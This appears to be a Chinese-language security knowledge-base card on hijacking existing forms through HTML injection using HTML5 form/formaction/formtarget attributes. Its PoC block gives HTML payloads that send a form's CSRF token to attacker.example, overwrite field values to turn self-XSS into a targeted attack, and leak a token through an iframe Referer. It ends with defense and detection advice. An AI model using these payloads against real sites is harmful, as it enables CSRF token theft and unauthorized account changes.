---
id: web-generic-csrf-html-injection-form-attribute-hijack-token-exfil
title: HTML 注入下用 HTML5 form* 属性劫持既有表单：借用户点击外带 CSRF token 或覆盖表单值
type: scenario
domain: web
path: web/generic/csrf
technique: html-injection-form-attribute-hijack
tags:
- html-injection
- csrf
- form-hijack
- formaction
- formtarget
- token-theft
- no-script
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1225
  verified_at: '2026-12-14T06:51:32+08:00'
  notes: 已对照原文全文与3张图核对：HTML5 form/formaction/formmethod/formtarget 属性表、input 关联既有表单劫持提交、同名参数取最后值覆盖、iframe+Referer 变体均与原文一致；原文无回连截图，confidence medium 合理；无 CVE/版本可填；与 dangling markup/JSONP 等卡为不同通道
url: /docs/web/generic/csrf/web-generic-csrf-html-injection-form-attribute-hijack-token-exfil/
draft: false
kb_aliases:
- form 属性劫持
- formaction 外带 token
- formtarget iframe 泄露
- HTML5 表单属性滥用
- self-XSS 升级定向攻击
- CSRF token 前端外带
---

## 一句话结论

当页面只允许受限 HTML 注入（无法执行脚本，如可发布带白名单标签的 public 内容或存在 self-XSS），而页面本身有含 CSRF token 的既有表单时，攻击者可注入 `<input>`/`<button>` 并用 HTML5 的 `form`、`formaction`、`formmethod`、`formtarget` 属性把注入元素关联到该表单：受害者点击后，表单字段（含 token）被以 GET/POST 发到攻击者服务器，或注入字段覆盖原值把 self-XSS 升级为定向攻击，全程不需要 JavaScript。

## 原理

- HTML5 允许表单关联元素通过 `form="<表单id>"` 属性归属到页面中任意既有 `<form>`，即使该元素物理上位于表单之外。
- 提交类元素（`type=submit/image`）可用 `formaction`/`formmethod`/`formenctype`/`formtarget` 覆盖表单自身的 `action`/`method`/`enctype`/`target`，且这种覆盖只影响本次提交。
- 因此注入一个 `<input type="submit" form="user-edit" formaction="https://evil" formmethod="GET" value="hijack">`，受害者点击后浏览器会把 `user-edit` 表单的全部字段（包括隐藏的 `token`）拼到攻击者 URL 上发出，攻击者在自己的访问日志里直接拿到 CSRF token。
- 同名参数取最后一个值：注入 `<input form="user-edit" name="notes" value="...">` 等字段可以覆盖原表单值，例如把 `public` 改成 `off`、把 `notes` 换成 payload，从而把只能自己触发的 self-XSS 变成"谁点谁中招"的定向攻击，甚至借 `user-delete` 这类表单让受害者误删账号。
- 变体（iframe + Referer）：页面若存在 URL 里带 token 的 iframe，且 iframe 无 sandbox 等限制，可用 `formtarget="<iframe name>"` 让提交/跳转发生在 iframe 内，通过 Referer 把 token 带出，绕过 `<a>` 上 no-referrer 的限制。

## 触发条件

- 存在可注入 `<input>`/`<button>` 等表单关联标签的 HTML 注入点（标签白名单允许，脚本被过滤）。
- 页面中存在包含 CSRF token 或敏感字段的既有 `<form>`，其 id 可预测/可见。
- 受害者会点击注入的提交按钮（定向发送给管理员/目标用户）。
- 浏览器支持 HTML5 表单属性（现代浏览器默认支持）。

## 利用步骤

1. 在注入点确认可用标签（`input`/`button`），并找到页面既有表单的 `id` 与字段名（含隐藏 token）。
2. 注入劫持提交按钮：`<input type="submit" form="<id>" formaction="https://attacker/" formmethod="GET" value="hijack">`。
3. 诱导受害者点击；攻击者服务器收到带全部表单字段（含 token）的请求。
4. 若要改行为而非单纯外带，注入同名字段覆盖原值（如 `name="public" value="off"`），把 self-XSS 升级为定向触发。
5. 若目标有带 token 的 iframe，改用 `formtarget="<iframe name>"` 借 Referer 外带。

## PoC

```html
<!-- 1) 外带既有表单全部字段（含隐藏 token） -->
<input type="submit" form="user-edit" formaction="https://attacker.example/" formmethod="GET" value="hijack">

<!-- 2) 覆盖原表单字段值，把 self-XSS 升级为定向攻击 -->
<input type="text" form="user-edit" name="notes" value="[xss-payload-here]">
<input type="text" form="user-edit" name="secert" value="on">
<input type="text" form="user-edit" name="public" value="off">
<input type="submit" form="user-edit" value="hijack">

<!-- 3) iframe + Referer 变体 -->
<iframe name="title_frame" src="/index?token=xxxx1234"></iframe>
<input type="submit" form="user-edit" formtarget="title_frame" formaction="https://attacker.example/" formmethod="GET" value="hijack">
```

## 变体与关联

- 变体：`formenctype` 可改变编码类型（如 `text/plain`）以配合某些后端/WAF；`formnovalidate` 跳过前端校验。
- 变体：`formtarget` 指向新窗口/iframe，控制提交结果的落点并借 Referer 外带 URL 中的 token。
- 关联：[[web-generic-csrf-xss-same-origin-token-iframe-bypass]]（有同源 XSS 时用 iframe 读 token；本文是无脚本 HTML 注入下的替代路径）；[[web-generic-xs-leaks-css-attribute-selector-exfil]]（同为受限注入下的 token 外带，走 CSS 侧信道）。
- 边界：需要 HTML 注入点允许表单关联标签且受害者点击；表单 id/字段名需可获知；若站点对表单提交做二次校验/确认，外带效果受限。

## 检测与防御

- 防御：对用户可注入内容做标签/属性白名单，禁止 `form`、`formaction`、`formmethod`、`formtarget`、`formenctype` 等属性；对敏感表单加二次确认/验证码；CSRF token 与用户操作强绑定并缩短有效期。
- 检测：用户内容中出现 `form=`/`formaction=` 指向外部域名的标签；页面上出现归属既有表单的可疑提交按钮；CSRF token 在短时间内被不同来源使用。
